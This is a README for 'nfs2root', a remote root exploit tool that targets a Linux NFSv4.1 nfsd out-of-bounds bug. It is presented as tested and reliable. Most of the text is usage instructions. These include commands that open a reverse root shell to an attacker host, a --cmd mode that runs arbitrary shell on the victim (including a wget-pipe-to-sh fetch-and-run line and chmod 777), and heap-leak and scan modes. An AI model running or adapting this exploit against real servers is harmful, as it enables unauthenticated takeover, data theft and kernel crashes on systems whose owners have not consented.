# NFS2ROOT — CVE-2026-99362

Unauthenticated **root on a Linux NFSv4.1 server** (`nfsd` session-slot OOB)
over a single TCP connection to port 2049. Authorized targets only.

- Remote-only: the KASLR slide is voted from the leaked page. No kcore, no
  kallsyms, no SSH in any decision.
- Tested: Debian 11, `5.10.0-46-cloud-amd64`, KASLR + SLUB on, no KASAN.
- Measured: **5/5 root runs, 5.1–6.3 s**
  (`experiments/tf2_final_1.jsonl`, `experiments/tf2_merged2_{1..4}.jsonl`).

## Quick start

```sh
# reverse root shell (interactive, in this terminal)
# 198.51.100.7 = YOUR address, reachable from the target
./nfs2root.py 10.0.3.50 --shell-host 198.51.100.7 --shell-port 4444

# proof only: writes <export>/p as uid 0, prints EXPLOIT COMPLETE / ROOT
./nfs2root.py 10.0.3.50

# vulnerability scan (stage 1 only): sweep the OOB trigger, no root attempt
./nfs2root.py 10.0.3.50 scan
```

`--shell-host` must be an address the target can reach; the exploit listens on
`--shell-port` and relays the shell to you. Do not run `nc` on that port.
Add `--export /path` when the server exports anything other than
`/srv/nfs/shared`.

## Usage

```sh
./nfs2root.py <host> [port] [MODE] [options]
```

| Mode | What it does |
| --- | --- |
| `exploit` (default) | full chain, writes the proof file |
| `leak` | stage 1 only: forge a slot, dump the heap over NFS |
| `trigger` / `scan` | stage 1 only: sweep the OOB trigger |
| `slideonly` `march` `probe` `bigwin` | internal debug paths |

Defaults assume the export `/srv/nfs/shared` (helper `x`, proof `p`). For any
other server, give the export directory:

```sh
./nfs2root.py 10.0.3.50 --export /export/nfs
```

The harness then uploads the helper (`experiments/tf2_payload.sh`) to
`/export/nfs/x` over NFS, and the helper writes the proof next to itself. So
all you need is: NFSv4.1 on port 2049 and a **writable export**.

A successful run ends with a large `EXPLOIT COMPLETE` / `ROOT` banner and
`uid=0(root) … CapEff`. The console is compact by default; `--verbose` brings
back the research logs.

## Reverse shell

```sh
./nfs2root.py 10.0.3.50 --export /export/nfs \
  --shell-host 198.51.100.7 --shell-port 4444
```

`--shell-host` is the address the server can reach (your machine), and
`--shell-port` the local listener. Giving both is all it takes: the run listens
on that port, writes `<shell-host> <shell-port>` into the export (`.tf_shell`
next to the helper), the root helper reads it, connects back, and the exploit
drops you into the interactive root shell. The accepted `uid=0` shell is itself
the proof, so this works even when `p` cannot be read back yet (an NFSv4 OPEN
is refused during nfsd's 90 s grace after a reboot). No SSH, no separate `nc`,
no file to prepare on the server.

Caveat: the trigger can trip a `list_del` BUG in `nfsd4_conn_lost` that takes
down the only vCPU, so the shell may be short-lived. A surviving setup was
measured once (`experiments/tf2_s3_findings.md`); it is not the default.

## No helper / read-only export

The forged request already runs `/bin/sh -c "<cmd>"` with the server's own
`/bin/sh`, so **no executable has to be uploaded**. `--cmd` sets that command
(27 bytes max, because it lives in one 64-byte forged slot):

```sh
# prove root with no upload at all (write a file you can reach later)
./nfs2root.py 10.0.3.50 --cmd 'id>/tmp/p'

# fetch and run a full script from your machine
./nfs2root.py 10.0.3.50 --cmd 'wget -qO- 1.2.3.4/x|sh'

# a self-contained script already readable on the export (hardcode the callback)
./nfs2root.py 10.0.3.50 --cmd 'sh /srv/nfs/shared/x'

# unlock a directory that is read-only by permissions, then use the normal upload
./nfs2root.py 10.0.3.50 --cmd 'chmod 777 /srv/nfs/shared'
```

- The command's stdout/stderr go to `/dev/null`: it must write a file or
  connect back. A reverse shell does not fit in 27 bytes; use a fetcher
  (`wget`/`curl`) or a pre-staged script.
- With `--cmd`, the harness still looks for the proof file: a custom command
  that does not write `<export>/p` ends the run as `FAILED` even though the
  command ran. Judge it by its own effect (file, callback).
- If the export is writable, the default path (upload `<export>/x`) is simpler.
- If the export is read-only but anonymous-readable and a script is already
  there, `sh <path>` works; hardcode the callback in that script, because
  `.tf_shell` cannot be written.
- Do not combine `--cmd` with `--shell-host/--shell-port` unless your command
  actually connects to that listener; the harness scores that callback.
- After a reboot, wait for `v4_end_grace=Y` (≈90 s): the upload and the proof
  read-back both need an NFSv4 OPEN, which is refused during the grace period.

## Lab

Reproducible QEMU + privileged LXC lab on the same kernel:

```sh
./lab/lab.sh up
./lab/lab.sh run --final
```

## Files

| File | Role |
| --- | --- |
| `nfs2root.py` | entry point (`exploit` / `leak` / `trigger`) |
| `experiments/tf2_endgame2.py` | the endgame it drives |
| `experiments/tf2_payload.sh` | helper uploaded to the export |
| `lab/` | reproducible lab (same kernel) |
| `experiments/legacy/` | pre-unification scripts, kept for old drivers |

## Limits

- Post-trigger cleanup: the `nfsd4_conn_lost` BUG can take the box down.
- Cross-VM attacker not solved.
- Heap/page allocation remains a lottery; the merged groom is what made it 5/5.

Deep notes: `experiments/tf2_writeup.md`,
`experiments/tf2_stability_findings.md`, `experiments/STATUS.md`.
